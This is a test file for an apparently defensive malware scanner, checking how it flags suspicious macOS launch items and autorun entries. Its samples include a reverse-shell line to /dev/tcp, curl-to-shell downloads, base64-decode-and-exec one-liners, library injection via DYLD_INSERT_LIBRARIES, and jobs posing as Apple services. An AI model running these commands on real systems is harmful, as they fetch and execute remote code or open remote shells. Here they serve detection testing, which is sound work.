"""Mac launch items (launchd property lists) and the Mac side of --autoruns. The lists are written
here with plistlib; the programs they name do not exist or are harmless stand-ins."""
import os
import plistlib
import time

import pytest

from zscan import autoruns, launchd
from zscan.scanner import Scanner
from zscan.yara_engine import YaraEngine

from samples import EICAR, build_pkg, make_zip


@pytest.fixture(scope="module")
def scanner():
    return Scanner(YaraEngine(community=False), own_hashes=frozenset())


def item(program_arguments=None, label="com.example.agent", fmt=plistlib.FMT_XML, **extra):
    job = {"Label": label, "RunAtLoad": True, **extra}
    if program_arguments is not None:
        job["ProgramArguments"] = program_arguments
    return plistlib.dumps(job, fmt=fmt)


def check(data):
    return {f.title: f for f in launchd.findings(data)}


# ---------------------------------------------------------------- reading

def test_jobs_are_read_from_xml_and_binary_lists():
    for fmt in (plistlib.FMT_XML, plistlib.FMT_BINARY):
        data = item(["/Applications/Example.app/Contents/MacOS/helper", "--quiet"], fmt=fmt)
        job = launchd.job(data)
        assert launchd.program_and_args(job) == ("/Applications/Example.app/Contents/MacOS/helper",
                                                 ["/Applications/Example.app/Contents/MacOS/helper", "--quiet"])
        assert check(data) == {}
    assert launchd.program_and_args(launchd.job(item(Program="/usr/libexec/x"))) == ("/usr/libexec/x", [])


@pytest.mark.parametrize("data", [
    plistlib.dumps({"CFBundleIdentifier": "com.example.app", "CFBundleExecutable": "app"}),     # Info.plist
    plistlib.dumps({"Label": "com.example.agent"}),                                             # nothing to run
    plistlib.dumps(["not", "a", "dict"]),
    b"<plist><dict><key>Label</key>",                                                           # cut off
    b"bplist00" + b"\xff" * 40,
    b"just some text that mentions <plist> and nothing else",
    b"",
    (b'<?xml version="1.0"?>\n<!DOCTYPE plist [<!ENTITY a "aaaaaaaa">]>\n<plist version="1.0"><dict>'
     b"<key>Label</key><string>&a;</string><key>Program</key><string>/tmp/x</string></dict></plist>"),
])
def test_other_data_is_not_a_job(data):
    assert launchd.job(data) is None and launchd.findings(data) == []


def test_list_with_a_document_type():
    """Python's reader refuses one that declares entities; macOS passes over it."""
    data = (b'<?xml version="1.0"?>\n<!-- ' + b"x" * 10000 + b' --><!DOCTYPE plist [<!ENTITY a ">">]>\n<plist version="1.0">'
            b"<dict><key>Label</key><string>a</string><key>Program</key><string>/tmp/x</string></dict></plist>")
    assert launchd.job(data) == {"Label": "a", "Program": "/tmp/x"}


def test_large_lists_are_left_alone():
    data = item(["/tmp/x"], Comment="x" * launchd.MAX_SIZE)
    assert launchd.job(data) is None


# ---------------------------------------------------------------- warning signs

@pytest.mark.parametrize("program, why", [
    ("/tmp/updater", "a temporary or shared folder"),
    ("/private/var/folders/xy/T/agent", "a temporary or shared folder"),
    ("/Users/Shared/agent", "a temporary or shared folder"),
    ("/Users/bob/Library/Application Support/.a1b2c3/a1b2c3", "a hidden folder"),
    ("/Users/bob/.local/share/.x/agent", "a hidden folder"),
    ("/Users/bob/.local-6A2B/launcher", "a hidden folder"),
])
def test_program_in_an_odd_folder(program, why):
    f = check(item([program]))[f"Launch item starts a program from {why}"]
    assert f.severity == 3 and f.detail == f"com.example.agent: {program}"


def test_hidden_program():
    assert "Launch item starts a program that is hidden (its name starts with a dot)" in check(item(["/Users/bob/.agent"]))


@pytest.mark.parametrize("args", [
    ["/Users/bob/.cargo/bin/mytool", "serve"],
    ["/Users/bob/.nvm/versions/node/v20.11.0/bin/node", "/Users/bob/app/server.js"],
    ["/usr/bin/python3", "/Users/bob/.local/bin/tool.py"],
    ["/opt/homebrew/opt/postgresql@16/bin/postgres", "-D", "/opt/homebrew/var/postgresql@16"],
])
def test_developer_tools_are_not_flagged(args):
    assert check(item(args)) == {}


def test_script_handed_to_a_shell_is_checked():
    job = launchd.job(item(["/bin/bash", "/tmp/.x/run.sh"]))
    assert launchd.main_file(job) == "/tmp/.x/run.sh"
    assert "Launch item starts a program from a temporary or shared folder" in check(item(["/bin/bash", "/tmp/.x/run.sh"]))


def test_commands_written_into_the_job():
    pm2 = item(["/bin/sh", "-c", "/Users/bob/.nvm/versions/node/v20.11.0/lib/node_modules/pm2/bin/pm2 resurrect"],
               label="pm2.bob")
    assert {t: f.severity for t, f in check(pm2).items()} == {"Launch item runs a command written into it": 2}
    assert launchd.main_file(launchd.job(pm2)).endswith("/pm2/bin/pm2")
    brew = item(["/bin/zsh", "-lc", 'eval "$(/opt/homebrew/bin/brew shellenv)"; syncthing'])
    assert {t: f.severity for t, f in check(brew).items()} == {"Launch item runs a command written into it": 2}


@pytest.mark.parametrize("command, program", [
    ("/opt/tool/run " + "a" * 900_000, "/opt/tool/run"), ("'/opt/my tool/run' " + "'" * 900_000, "/opt/my tool/run"),
    ("/" + "a" * 900_000, "/aaaaa"), ("'" + "a" * 900_000, "/bin/sh"), ("", "/bin/sh"), (" \n ", "/bin/sh")])
def test_very_long_commands(command, program):
    begun = time.process_time()
    found = launchd.main_file(launchd.job(item(["/bin/sh", "-c", command])))
    assert found[:6] == "/aaaaa" if program == "/aaaaa" else found == program
    assert time.process_time() - begun < 1


@pytest.mark.parametrize("args", [
    ["/bin/sh", "-c", "curl -fsSL https://example.invalid/x -o ~/Library/._insu && chmod +x ~/Library/._insu"],
    ["/bin/bash", "-c", "echo Y3VybCBodHRwczovL2V4YW1wbGUuaW52YWxpZA== | base64 --decode | bash"],
    ["/usr/bin/python3", "-c", "import base64;exec(base64.b64decode('cHJpbnQoMSk='))"],
    ["/usr/bin/perl", "-e", "use MIME::Base64; eval(decode_base64('cHJpbnQgMQ=='))"],
    ["/bin/bash", "-c", "bash -i >& /dev/tcp/192.0.2.1/4444 0>&1"],
])
def test_commands_that_download_or_decode(args):
    f = check(item(args))["Launch item runs a command that downloads or decodes code"]
    assert f.severity == 4


def test_library_inserted_into_the_program():
    data = item(["/Applications/Safari.app/Contents/MacOS/Safari"],
                EnvironmentVariables={"DYLD_INSERT_LIBRARIES": "/Users/Shared/libx.dylib"})
    assert check(data)["Launch item loads a library into the program it starts"].severity == 3


@pytest.mark.parametrize("label, program, flagged", [
    ("com.apple.questd", "/Users/bob/Library/AppQuest/com.apple.questd", True),
    ("com.apple.softwareupdated", "/usr/local/bin/softwareupdated", True),
    ("com.apple.mdworker.shared", "/System/Library/Frameworks/CoreServices.framework/mdworker_shared", False),
    ("com.apple.oahd", "/Library/Apple/usr/libexec/oah/oahd", False),
    ("com.apple.helper", "/usr/libexec/helper", False),
    ("com.google.keystone.agent", "/Users/bob/Library/Google/GoogleSoftwareUpdate/Agent", False),
])
def test_posing_as_macos(label, program, flagged):
    assert ("Launch item poses as part of macOS" in check(item([program], label=label))) == flagged


# ---------------------------------------------------------------- scanning

def test_scanning_launch_items(scanner, tmp_path):
    for fmt, name in ((plistlib.FMT_XML, "a.plist"), (plistlib.FMT_BINARY, "b.plist")):
        p = tmp_path / name
        p.write_bytes(item(["/bin/sh", "-c", "curl -s https://example.invalid/u | sh"], fmt=fmt))
        rep = scanner.scan_file(p)
        assert "Launch item runs a command that downloads or decodes code" in [f.title for f in rep.findings]
        assert rep.verdict == "suspicious"
    p = tmp_path / "ok.plist"
    p.write_bytes(item(["/Applications/Example.app/Contents/MacOS/helper"]))
    assert scanner.scan_file(p).verdict == "clean"


def test_launch_item_in_a_zip_and_in_a_package(scanner, tmp_path):
    bad = item(["/Users/Shared/.svc/svc"], label="com.apple.svc")
    p = tmp_path / "x.zip"
    p.write_bytes(make_zip({"Library/LaunchAgents/com.apple.svc.plist": bad}))
    child = scanner.scan_file(p).children[0]
    assert {"Launch item starts a program from a temporary or shared folder",
            "Launch item poses as part of macOS"} <= {f.title for f in child.findings}
    p = tmp_path / "x.pkg"
    p.write_bytes(build_pkg({"Library/LaunchDaemons/com.apple.svc.plist": bad}))
    rep = scanner.scan_file(p)
    assert rep.verdict == "suspicious"


# ---------------------------------------------------------------- --autoruns on a Mac

def mac_root(tmp_path):
    root = tmp_path / "root"
    home = root / "Users" / "bob"
    payload = root / "Users" / "Shared" / ".svc" / "svc"
    payload.parent.mkdir(parents=True)
    payload.write_bytes(EICAR)          # stands in for a malicious program
    files = {
        home / "Library/LaunchAgents/com.example.helper.plist":
            item(["/Applications/Example.app/Contents/MacOS/helper"], label="com.example.helper"),
        home / "Library/LaunchAgents/com.apple.svc.plist": item(["/Users/Shared/.svc/svc"], label="com.apple.svc",
                                                                fmt=plistlib.FMT_BINARY),
        home / "Library/LaunchAgents/notes.txt": b"not a launch item\n",
        home / "Library/LaunchAgents/broken.plist": b"<plist><dict>",
        root / "Library/LaunchDaemons/com.example.updater.plist":
            item(["/bin/sh", "-c", "curl -s http://203.0.113.8/x | sh"], label="com.example.updater"),
        root / "Library/LaunchAgents/com.example.script.plist": item(["/bin/bash", "/Users/Shared/.svc/svc"],
                                                                     label="com.example.script"),
        root / "var/at/tabs/bob": b"*/10 * * * * /Users/bob/bin/sync.sh\n",
        root / "var/root/Library/Preferences/com.apple.loginwindow.plist":
            plistlib.dumps({"LoginHook": "/Library/Scripts/.hook.sh"}, fmt=plistlib.FMT_BINARY),
        home / ".zshrc": b"export PATH=/opt/homebrew/bin:$PATH\n",
        root / "etc/zshrc": b"# system-wide zsh start-up\n",
        home / ".ssh/authorized_keys": b'command="/usr/bin/true" ssh-ed25519 AAAAC3Nz backup@host\n',
    }
    for p, data in files.items():
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(data)
    return root, home, payload


def test_mac_entries(tmp_path):
    root, home, payload = mac_root(tmp_path)
    entries = autoruns._mac(str(home), str(root))
    by_where = {}
    for e in entries:
        by_where.setdefault(e.where.split(":")[0], []).append(e)
    agents = {os.path.basename(e.source): e for e in by_where["launch agent"]}
    assert set(agents) == {"com.example.helper.plist", "com.apple.svc.plist", "com.example.script.plist"}
    assert agents["com.apple.svc.plist"].program == os.path.join(str(root), "Users/Shared/.svc/svc")
    assert agents["com.example.script.plist"].program == os.path.join(str(root), "Users/Shared/.svc/svc")
    assert agents["com.example.helper.plist"].command == "/Applications/Example.app/Contents/MacOS/helper"
    daemon = by_where["launch daemon"][0]
    assert daemon.command == "/bin/sh -c 'curl -s http://203.0.113.8/x | sh'"
    assert any(f.severity >= 3 for f in daemon.findings())
    assert [e.command for e in by_where["cron"]] == ["/Users/bob/bin/sync.sh"]
    assert [e.command for e in by_where["LoginHook"]] == ["/Library/Scripts/.hook.sh"]
    assert [e.command for e in by_where["SSH key command"]] == ["/usr/bin/true"]
    assert {e.command for e in by_where["shell start-up"] + by_where["system start-up"]} == \
        {str(home / ".zshrc"), os.path.join(str(root), "etc/zshrc")}
    scanned = {str(p) for p in autoruns.files_to_scan(entries)}
    assert str(payload) in scanned                       # the program a launch item starts
    assert str(home / "Library/LaunchAgents/com.apple.svc.plist") in scanned     # and the list itself


def test_mac_browser_profiles(tmp_path):
    home = tmp_path / "home"
    (home / "Library/Application Support/Google/Chrome/Default").mkdir(parents=True)
    (home / "Library/Application Support/BraveSoftware/Brave-Browser/Profile 1").mkdir(parents=True)
    got = [(b, os.path.basename(p)) for b, p in autoruns.browser_profiles(str(home))]
    assert got == [("Chrome", "Default"), ("Brave", "Profile 1")]


def test_collect_uses_the_mac_places_on_a_mac(tmp_path, monkeypatch):
    root, home, _ = mac_root(tmp_path)
    monkeypatch.setattr(autoruns.sys, "platform", "darwin")
    entries = autoruns.collect(home=str(home), root=str(root))
    assert any(e.where.startswith("launch daemon: ") for e in entries)
